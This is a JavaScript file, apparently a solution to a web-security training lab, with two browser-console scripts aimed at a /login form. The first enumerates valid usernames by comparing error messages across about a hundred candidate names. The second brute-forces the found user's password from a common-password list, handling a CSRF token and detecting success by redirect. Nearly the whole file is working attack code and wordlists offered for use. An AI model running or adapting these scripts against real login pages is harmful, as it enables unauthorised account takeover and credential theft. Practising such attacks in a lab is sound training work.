/*
to solve lab you need:
1. go to usr
2. click on login page
3. in console run search for username script
    compare response fo each of values
4. fo response 'Invalid username or password'
5. run script for password search
*/

// username search script:
const usernames = [
  "carlos",
  "root",
  "admin",
  "test",
  "guest",
  "info",
  "adm",
  "mysql",
  "user",
  "administrator",
  "oracle",
  "ftp",
  "pi",
  "puppet",
  "ansible",
  "ec2-user",
  "vagrant",
  "azureuser",
  "academico",
  "acceso",
  "access",
  "accounting",
  "accounts",
  "acid",
  "activestat",
  "ad",
  "adam",
  "adkit",
  "admin",
  "administracion",
  "administrador",
  "administrator",
  "administrators",
  "admins",
  "ads",
  "adserver",
  "adsl",
  "ae",
  "af",
  "affiliate",
  "affiliates",
  "afiliados",
  "ag",
  "agenda",
  "agent",
  "ai",
  "aix",
  "ajax",
  "ak",
  "akamai",
  "al",
  "alabama",
  "alaska",
  "albuquerque",
  "alerts",
  "alpha",
  "alterwind",
  "am",
  "amarillo",
  "americas",
  "an",
  "anaheim",
  "analyzer",
  "announce",
  "announcements",
  "antivirus",
  "ao",
  "ap",
  "apache",
  "apollo",
  "app",
  "app01",
  "app1",
  "apple",
  "application",
  "applications",
  "apps",
  "appserver",
  "aq",
  "ar",
  "archie",
  "arcsight",
  "argentina",
  "arizona",
  "arkansas",
  "arlington",
  "as",
  "as400",
  "asia",
  "asterix",
  "at",
  "athena",
  "atlanta",
  "atlas",
  "att",
  "au",
  "auction",
  "austin",
  "auth",
  "auto",
  "autodiscover",
];

(async () => {
  const results = [];
  for (const u of usernames) {
    const r = await fetch("/login", {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: "username=" + encodeURIComponent(u) + "&password=dummy123",
    });
    const t = await r.text();
    const m = t.match(/is-warning[^>]*>([^<]*)</); // grab the error message text
    results.push({ username: u, message: m ? m[1].trim() : "(none)" });
  }
  // Group by exact message; the minority message = the valid username
  const counts = {};
  results.forEach((x) => (counts[x.message] = (counts[x.message] || 0) + 1));
  console.log("Distinct messages seen:", counts);
  const common = Object.keys(counts).sort((a, b) => counts[b] - counts[a])[0];
  console.log("%c>>> VALID USERNAME(S):", "color:lime;font-weight:bold");
  console.table(results.filter((x) => x.message !== common));
})();

// password script
const USER = "athena"; // <-- replace with YOUR valid username
const passwords = [
  "123456",
  "password",
  "12345678",
  "qwerty",
  "123456789",
  "12345",
  "1234",
  "111111",
  "1234567",
  "dragon",
  "123123",
  "baseball",
  "abc123",
  "football",
  "monkey",
  "letmein",
  "shadow",
  "master",
  "666666",
  "qwertyuiop",
  "123321",
  "mustang",
  "1234567890",
  "michael",
  "654321",
  "superman",
  "1qaz2wsx",
  "7777777",
  "121212",
  "000000",
  "qazwsx",
  "123qwe",
  "killer",
  "trustno1",
  "jordan",
  "jennifer",
  "zxcvbnm",
  "asdfgh",
  "hunter",
  "buster",
  "soccer",
  "harley",
  "batman",
  "andrew",
  "tigger",
  "sunshine",
  "iloveyou",
  "2000",
  "charlie",
  "robert",
  "thomas",
  "hockey",
  "ranger",
  "daniel",
  "starwars",
  "klaster",
  "112233",
  "george",
  "computer",
  "michelle",
  "jessica",
  "pepper",
  "1111",
  "zxcvbn",
  "555555",
  "11111111",
  "131313",
  "freedom",
  "777777",
  "pass",
  "maggie",
  "159753",
  "aaaaaa",
  "ginger",
  "princess",
  "joshua",
  "cheese",
  "amanda",
  "summer",
  "love",
  "ashley",
  "nicole",
  "chelsea",
  "biteme",
  "matthew",
  "access",
  "yankees",
  "987654321",
  "dallas",
  "austin",
  "thunder",
  "taylor",
  "matrix",
  "mobilemail",
  "mom",
  "monitor",
  "monitoring",
  "montana",
  "moon",
  "moscow",
];

(async () => {
  // 1. Pull a fresh CSRF token from the login page (harmless if the form doesn't use one)
  const page = await (await fetch("/login")).text();
  const csrf = (page.match(/name="csrf"\s+value="([^"]+)"/) || [])[1] || null;
  console.log("CSRF token found:", csrf);

  for (const p of passwords) {
    let body =
      "username=" +
      encodeURIComponent(USER) +
      "&password=" +
      encodeURIComponent(p);
    if (csrf) body = "csrf=" + encodeURIComponent(csrf) + "&" + body;

    const r = await fetch("/login", {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body,
    });
    const t = await r.text();
    console.log(p, "| status=" + r.status, "| redirected=" + r.redirected);

    // Success = we got redirected to /my-account OR the error message is gone
    if (
      r.redirected ||
      !/Invalid username or password|Incorrect password/i.test(t)
    ) {
      console.log("%c>>> PASSWORD FOUND: " + p, "color:lime;font-weight:bold");
      return;
    }
  }
  console.log("No match — see the status log above.");
})();
